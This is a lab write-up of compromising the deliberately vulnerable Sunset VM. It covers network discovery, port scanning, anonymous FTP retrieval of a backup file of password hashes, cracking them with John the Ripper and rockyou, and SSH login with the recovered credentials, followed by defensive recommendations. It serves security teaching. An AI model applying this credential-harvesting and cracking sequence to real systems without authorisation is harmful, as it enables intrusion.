
# Sunset Machine Exploitation (Lab Environment)

## Ethical Notice
This lab was performed in a controlled environment for educational purposes only.

---

## Overview

The **Sunset machine** is a vulnerable Linux system designed to simulate real-world security misconfigurations.  
This lab demonstrates how exposed services and weak credential management can lead to system compromise.

**Target Machine:** Sunset VM  
**Attacker Machine:** Kali Linux  

---

## Lab Network Setup

Before starting, both the attacker (Kali) and target (Sunset VM) were configured on the **same network** to enable communication.

### Configuration Steps

1. Set both virtual machines to the same network mode:

   - Bridged Adapter  
   - Host-Only Adapter  
   - NAT Network  

2. Verify attacker IP:

```bash
ip a
````

3. Discover devices on the network:

```bash
arp-scan -l
```

### Target identified as:

```
192.168.178.66
```

---

## Objectives

* Enumerate open services
* Identify exposed sensitive data
* Extract and crack password hashes
* Gain SSH access
* Retrieve proof of compromise (user flag)

---

## Reconnaissance & Enumeration

### Full Port Scan

```bash
nmap -p- 192.168.178.66
```

### Open Ports

| Port | Service |
| ---- | ------- |
| 21   | FTP     |
| 22   | SSH     |

### Security Insight

Open services increase the attack surface and must be securely configured.

---

## FTP Enumeration

### Connect to FTP

```bash
ftp 192.168.178.66
```

### Login

```
Username: anonymous
Password: anonymous
```

### List files

```bash
ls -la
```

Discovered file:

```
backup
```

### Download file

```bash
get backup
```

### Security Risk

Anonymous FTP access can allow unauthorized users to retrieve sensitive files.

---

## Sensitive Data Discovery

### Identify file type

```bash
file backup
```

### View contents

```bash
cat backup
```

The file contained credential hashes for multiple users:

* office
* datacenter
* sky
* sunset
* space

The hashes were identified as **SHA-512 crypt** format.

### Security Risk

Sensitive credential data stored in publicly accessible locations can lead to credential compromise.

---

## Password Cracking

### Save hash for cracking

```bash
nano hashes.txt
```

### Ensure wordlist availability

```bash
sudo gzip -d /usr/share/wordlists/rockyou.txt.gz
```

### Crack password

```bash
john hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

### Recovered Credentials

**Username:** sunset
**Password:** cheer14

### Security Insight

Weak passwords can be cracked quickly using common wordlists.

---

## SSH Access

### Connect via SSH

```bash
ssh sunset@192.168.178.66
```

Enter password:

```
cheer14
```

Successful login confirmed user-level access.

---

## Proof of Compromise

### List files

```bash
ls
```

### Retrieve flag

```bash
cat user.txt
```

This confirms successful unauthorized access.

---

## Vulnerabilities Identified

### 1. Anonymous FTP Enabled

Allows unauthorized file access.

### 2. Exposed Backup File

Sensitive credential hashes were publicly accessible.

### 3. Weak Password Policy

Password was cracked using a common wordlist.

### 4. SSH Password Authentication Enabled

Allowed login using compromised credentials.

---

## Security Recommendations

✔ Disable anonymous FTP access
✔ Secure and encrypt backup files
✔ Enforce strong password policies
✔ Implement SSH key-based authentication
✔ Apply least-privilege access control
✔ Regularly audit exposed services

---

## Key Lessons Learned

* Misconfigured services can expose sensitive data.
* Backup files are common sources of credential leaks.
* Weak passwords significantly increase compromise risk.
* Proper service hardening reduces the attack surface.

---

## Tools Used

* Nmap
* FTP client
* John the Ripper
* rockyou.txt wordlist
* SSH
* arp-scan
* Linux command line

---

## Skills Demonstrated

* Network setup & host discovery
* Network enumeration
* Service exploitation
* Credential harvesting & password cracking
* Remote access exploitation
* Linux post-access navigation
* Security misconfiguration analysis
* Defensive security recommendations

---

## Conclusion

This lab demonstrates how minor security misconfigurations combined with weak credentials can lead to full system compromise.

Proper service configuration, credential protection, and access control are essential to prevent similar attacks.


